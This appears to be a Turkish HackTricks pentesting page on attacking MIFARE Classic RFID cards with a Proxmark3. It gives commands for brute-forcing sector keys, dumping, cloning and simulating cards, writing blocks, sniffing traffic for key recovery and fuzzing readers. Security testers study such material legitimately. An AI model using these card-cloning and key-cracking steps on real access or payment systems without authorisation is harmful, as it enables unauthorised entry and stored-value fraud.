# Proxmark 3

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="attacking-rfid-systems-with-proxmark3"></span>Proxmark3 ile RFID Sistemlerine Saldırma

Aktif olarak sürdürülen RRG/Iceman Proxmark3 istemcisini ve eşleşen ürün yazılımını yükleyin; aşağıda gösterilen eski komutlar değişmiş olabileceğinden, komut sözdizimini kullandığınız derlemeyle doğrulayın.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="attacking-mifare-classic-1kb"></span>MIFARE Classic 1KB'ye Saldırma

MIFARE Classic 1K, her biri **4 bloktan** oluşan **16 sektöre** sahiptir; her blok **16 bayttır**. Üretici bloğu 0, UID/üretici verilerini içerir ve gerçek NXP kartlarında salt okunurdur; özel klon veya “sihirli” kartlar bu bloğun yeniden yazılmasına izin verebilir.<sup>[[1]](#references)[[2]](#references)</sup>\
Her sektöre erişmek için **2 anahtara** (**A** ve **B**) ihtiyacınız vardır; bu anahtarlar **her sektörün 3. bloğunda** (sektör fragmanında) saklanır. Sektör fragmanı ayrıca, 2 anahtarı kullanarak **her blok** için **okuma ve yazma** izinlerini belirleyen **erişim bitlerini** de saklar.\
Örneğin, ilkini biliyorsanız okuma, ikincisini biliyorsanız yazma izni vermek için 2 anahtar kullanışlıdır.

Çeşitli saldırılar gerçekleştirilebilir

```bash
proxmark3> hf mf #List attacks

proxmark3> hf mf chk *1 ? t ./client/default_keys.dic #Keys bruteforce
proxmark3> hf mf fchk 1 t # Improved keys BF

proxmark3> hf mf rdbl 0 A FFFFFFFFFFFF # Read block 0 with the key
proxmark3> hf mf rdsc 0 A FFFFFFFFFFFF # Read sector 0 with the key

proxmark3> hf mf dump 1 # Dump the information of the card (using creds inside dumpkeys.bin)
proxmark3> hf mf restore # Copy data to a new card
proxmark3> hf mf eload hf-mf-B46F6F79-data # Simulate card using dump
proxmark3> hf mf sim *1 u 8c61b5b4 # Simulate card using memory

proxmark3> hf mf eset 01 000102030405060708090a0b0c0d0e0f # Write those bytes to block 1
proxmark3> hf mf eget 01 # Read block 1
proxmark3> hf mf wrbl 01 B FFFFFFFFFFFF 000102030405060708090a0b0c0d0e0f # Write to the card
```

Proxmark3, hassas verileri bulmaya çalışmak için **Etiket ile Okuyucu arasındaki iletişimi** **dinleme** gibi başka işlemlere de olanak tanır. Bu kartta, kullanılan anahtarı hesaplamak için iletişimi dinleyebilirsiniz; çünkü kullanılan **kriptografik işlemler zayıftır** ve açık metin ile şifreli metni bilerek anahtarı hesaplayabilirsiniz (`mfkey64` aracı).<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="mifare-classic-quick-workflow-for-stored-value-abuse"></span>MiFare Classic'te saklanan değerin kötüye kullanımına yönelik hızlı iş akışı

Anahtar kurtarma, bakiye farklarını belirleme, bütünlük alanı ve UID klonlama adımları (Proxmark3 istemci dökümü ve sihirli kart sınırlamaları dahil) için [MiFare Classic'te çevrimdışı saklanan değerin değiştirilmesi](pentesting-rfid.md#mifare-classic-offline-stored-value-tampering-broken-crypto1) sayfasına bakın.

### <span class="translation-source-anchor" id="raw-commands"></span>Ham Komutlar

IoT sistemlerinde bazen **markasız veya ticari olmayan etiketler** kullanılır. Bu durumda, etiketlere özel **ham komutlar göndermek** için Proxmark3'ü kullanabilirsiniz.

```bash
proxmark3> hf search UID : 80 55 4b 6c ATQA : 00 04
SAK : 08 [2]
TYPE : NXP MIFARE CLASSIC 1k | Plus 2k SL1
  proprietary non iso14443-4 card found, RATS not supported
  No chinese magic backdoor command detected
  Prng detection: WEAK
  Valid ISO14443A Tag Found - Quitting Search
```

Bu bilgilerle kart ve kartla iletişim kurma yöntemi hakkında bilgi arayabilirsiniz. Proxmark3 şu tür ham komutlar gönderebilir: `hf 14a raw -p -b 7 26`

### <span class="translation-source-anchor" id="scripts"></span>Komut Dosyaları

Proxmark3 yazılımı, basit görevleri gerçekleştirmek için kullanabileceğiniz önceden yüklenmiş bir **otomasyon komut dosyaları** listesiyle birlikte gelir. Listenin tamamını görmek için `script list` komutunu kullanın. Ardından `script run` komutunu, komut dosyasının adını ekleyerek çalıştırın:

```
proxmark3> script run mfkeys
```

Etiket okuyucularını **fuzz testine tabi tutmak** için bir komut dosyası oluşturabilirsiniz. Bunun için **geçerli bir kartın** verilerini kopyaladıktan sonra bir veya daha fazla rastgele **baytı** **rastgeleleştiren** bir **Lua komut dosyası** yazın ve herhangi bir yinelemede **okuyucunun çöküp çökmediğini** kontrol edin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Proxmark3 wiki'si: HF MIFARE](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Mifare)
- [2] [Proxmark3 wiki: HF Magic kartları](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Magic-cards)
- [3] [NXP'nin MIFARE Classic Crypto1 hakkındaki açıklaması](https://www.mifare.net/en/products/chip-card-ics/mifare-classic/security-statement-on-crypto1-implementations/)
- [4] [NFC-kartı güvenlik açığının KioSoft Stored Value’da istismarı (SEC Consult)](https://sec-consult.com/vulnerability-lab/advisory/nfc-card-vulnerability-exploitation-leading-to-free-top-up-kiosoft-payment-solution/)
- [5] [RRG/Iceman Proxmark3 — Linux kurulumu](https://github.com/RfidResearchGroup/proxmark3/blob/master/doc/md/Installation_Instructions/Linux-Installation-Instructions.md)

{{#include ../../banners/hacktricks-training.md}}
